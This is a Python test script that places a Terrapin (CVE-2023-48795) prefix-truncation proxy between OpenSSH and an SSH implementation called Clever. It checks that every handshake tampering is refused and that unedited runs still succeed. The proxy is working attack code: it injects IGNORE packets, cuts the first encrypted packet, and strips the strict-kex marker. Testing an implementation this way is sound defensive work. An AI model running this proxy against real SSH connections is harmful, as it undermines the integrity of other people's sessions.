#!/usr/bin/env python3
"""A Terrapin attacker (CVE-2023-48795) on the wire between real peers: OpenSSH's ssh with Clever's
server, and Clever's client with OpenSSH's sshd. The attack inserts a packet into the unencrypted
handshake, and cuts the first encrypted packet to put the sequence numbers back in step. Every
attack must end the connection before a command runs; without an edit the same path must work.

    terrapin.py PEER CLEVER_PORT SSHD_PORT PROXY_PORT DIR USER
"""
import os, socket, struct, subprocess, sys, threading

peer, cport, sport, pport, d, user = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4]), sys.argv[5], sys.argv[6]
IGNORE = struct.pack(">IB", 12, 6) + bytes([2, 0, 0, 0, 0]) + bytes(6)


def pump(src, dst, insert_at, cut, strip):
    """One direction: packets are counted until NEWKEYS; then the stream is opaque."""
    buf, seen, version, open_ = b"", 0, False, False
    try:
        while True:
            x = src.recv(65536)
            if not x:
                break
            buf += x
            while buf:
                if not version:
                    i = buf.find(b"\n")
                    if i < 0:
                        break
                    dst.sendall(buf[:i + 1]); buf = buf[i + 1:]; version = True
                    continue
                if open_:
                    if cut:                                   # the first encrypted packet: 4 + length + 16, length unknown: cut its whole segment
                        n = min(len(buf), cut); buf = buf[n:]; cut -= n
                        continue
                    dst.sendall(buf); buf = b""
                    continue
                if len(buf) < 4 or len(buf) < 4 + struct.unpack(">I", buf[:4])[0]:
                    break
                n = 4 + struct.unpack(">I", buf[:4])[0]
                pkt, buf = buf[:n], buf[n:]
                if strip and pkt[5] == 20:
                    pkt = pkt.replace(b"kex-strict-", b"kex-strixt-")
                if seen == insert_at:
                    dst.sendall(IGNORE)
                dst.sendall(pkt); seen += 1
                if pkt[5] == 21:
                    open_ = True
    except OSError:
        pass
    for s in (src, dst):
        try:
            s.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass


def proxy(target, c2s, s2c):
    l = socket.socket(); l.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); l.bind(("127.0.0.1", pport)); l.listen(1)

    def run():
        a, _ = l.accept(); l.close()
        b = socket.create_connection(("127.0.0.1", target))
        t = [threading.Thread(target=pump, args=(a, b) + c2s), threading.Thread(target=pump, args=(b, a) + s2c)]
        for x in t:
            x.daemon = True; x.start()
        for x in t:
            x.join()
        a.close(); b.close()
    th = threading.Thread(target=run, daemon=True); th.start()
    return th


none = (-1, 0, False)
attacks = [("no edit", none, none)]
for at in (0, 1, 2):
    attacks += [(f"IGNORE before packet {at} to the server, one packet cut", (at, 44, False), none), (f"IGNORE before packet {at} to the client, one packet cut", none, (at, 44, False))]
attacks += [("the marker stripped from the client's KEXINIT", (-1, 0, True), none), ("the marker stripped from the server's KEXINIT", none, (-1, 0, True)),
            ("the first encrypted packet cut, to the server", (-1, 44, False), none), ("the first encrypted packet cut, to the client", none, (-1, 44, False))]
opt = ["-F", "none", "-o", "IdentityAgent=none", "-o", "IdentitiesOnly=yes", "-o", f"UserKnownHostsFile={d}/kh2", "-o", "GlobalKnownHostsFile=/dev/null", "-o", "UpdateHostKeys=no",
       "-o", "StrictHostKeyChecking=yes", "-o", "LogLevel=ERROR", "-o", "ConnectTimeout=5", "-i", f"{d}/uk", "-p", str(pport), "-o", "Ciphers=chacha20-poly1305@openssh.com"]
key = " ".join(open(f"{d}/hk.pub").read().split()[:2])
open(f"{d}/kh2", "w").write(f"[127.0.0.1]:{pport} {key}\n")
done = 0
for name, c2s, s2c in attacks:
    for who in ("ssh to clever's server", "clever's client to sshd"):
        th = proxy(cport if who.startswith("ssh") else sport, c2s, s2c)
        if who.startswith("ssh"):
            cmd, want = ["ssh"] + opt + ["127.0.0.1", "ping"], "clever-ssh: ping\n"
        else:
            cmd, want = [peer, "client", str(pport), f"{d}/uk", user, f"{d}/hk", "echo pong"], "pong\n"
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=20 if name == "no edit" else 5)
            ok = r.returncode == 0 and r.stdout == want
        except subprocess.TimeoutExpired:
            ok = False
        th.join(6)
        if ok != (name == "no edit"):
            print(f"FAIL: {name}, {who}: {'worked' if ok else 'failed'}: {r.stderr}"); sys.exit(1)
        done += 1
print(f"   Terrapin between real peers: {done - 2} attacks, all refused; the 2 unedited runs worked")
